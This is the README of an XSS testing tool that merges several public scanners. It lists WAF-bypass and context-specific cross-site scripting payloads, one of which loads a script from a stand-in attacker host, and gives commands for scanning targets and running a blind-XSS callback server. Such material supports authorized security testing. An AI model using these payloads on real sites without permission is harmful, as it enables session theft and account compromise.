# Advanced-xss

A unified XSS testing framework that combines the features of:

| Source tool | Features integrated |
|---|---|
| **xsser** (epsylon/xsser) | GET/POST/header/cookie/path injection, reflection detection, WAF-bypass payloads |
| **XSStrike** (s0md3v/XSStrike) | Context-aware intelligent payload generation, execution confirmation |
| **kxss** (Emoe/kxss) | Form/parameter crawling, DOM source and sink discovery |
| **Arjun** (s0md3v/Arjun) | HTTP parameter mining (response-diff based hidden parameter discovery) |
| **ParamSpider** (devanshbatham/ParamSpider) | JS file & Wayback Machine parameter extraction |
| **xsshunter-express** (mandatoryprogrammer/xsshunter-express) | Out-of-band / blind XSS callback server and beacon logging |
| **DOM Invader** (PortSwigger) | DOM source→sink analysis, hash/fragment injection, postMessage detection |
| **dalfox** (hahwul/dalfox) | Reflected/DOM/static analysis, context-based payload selection |
| **PortSwigger XSS Cheat Sheet** | Context-categorized payloads (HTML, attribute, JS, CSS, URL, SVG, polyglot, bypass, OOB) |

## WAF Bypass & XSS Payloads —

**WAF Bypass Payloads (`payloads/cheatsheet.py` → `BYPASS_PAYLOADS`):**
- Case variation: `<ScrIpt>alert(1)</ScrIpt>`
- Escape obfuscation: `<script>ale\\rt(1)</script>`
- Hex encoding: `<script>al\\x65rt(1)</script>`
- Comma bypass: `<script>a,l,e,r,t,(,1,)</script>`
- String concat eval: `<script>eval('al'+'ert(1)')</script>`
- Bracket access: `<script>top['ale'+'rt'](1)</script>`
- Encoded script tag: `<%2573cript>alert(1)</%2573cript>`
- External script src: `<script src=//attacker.com/xss.js>`

**XSS Payload Categories:**
- HTML injection: `<script>`, `<body onload>`, `<iframe>`, `<details open ontoggle>`, `<audio onerror>`
- Attribute injection: `onmouseover`, `autofocus onfocus`, `onclick`, `onload`, `onerror`
- JavaScript context: `'-alert(1)-'`, `\");alert(1);//`, template injections `${alert(1)}`
- CSS injection: `@import`, `<link rel=stylesheet>`, `background:url('javascript:...')`
- URL injection: `javascript:`, `data:text/html`, `vbscript:`
- SVG injection: `<svg onload>`, `<animate onbegin>`, `<foreignObject>` XSS
- Polyglots: multi-context working payloads
- OOB / Blind XSS: callback-based beacons (xsshunter-express style)

## Installation

```bash
cd "C:\Users\sunji\opencode\xss-combined-tool"
python -m pip install -r requirements.txt
```

Requires: `requests`, `beautifulsoup4`, `lxml`, `colorama`, `tqdm`, `python-dateutil`.

## Usage

Full pipeline (crawl → reflected scan → DOM scan → OOB scan):

```bash
python main.py -u "https://target.com/search?q=test" --crawl --scan --dom --oob
```

POST data:

```bash
python main.py -u "https://target.com/comment" --data "name=test&comment=hello" --scan
```

With cookies and proxy (Burp Suite):

```bash
python main.py -u "https://target.com/page" --cookie "session=abc123" \
  --header "X-Forwarded-For: 127.0.0.1" --proxy http://127.0.0.1:8080 --scan
```

Start out-of-band (XSS Hunter) callback server:

```bash
python main.py --oob-server --oob-host 0.0.0.0 --oob-port 8888
```

## Output

Reports are written to the `reports/` folder:

- `xss_report_<timestamp>.json` — full structured findings
- `xss_report_<timestamp>.csv` — spreadsheet-friendly findings
- `xss_report_<timestamp>.html` — human-readable report with severity colors

Beacons from the callback server are logged to `xss_hunter_beacons.json`.

## Legal / ethical notice

Use this tool **only on targets you own or have explicit written permission to test**. Unauthorized XSS scanning may violate laws and terms of service. The author is not responsible for any misuse.

## Disclaimer

This is a security-testing helper for authorized assessments. Payloads are drawn from public research (PortSwigger XSS Cheat Sheet and related open source projects). Always validate findings manually before reporting.

## Credits

Developed by: **r00t_d3f4ult**  
GitHub: https://github.com/Sunjid-Ahmed
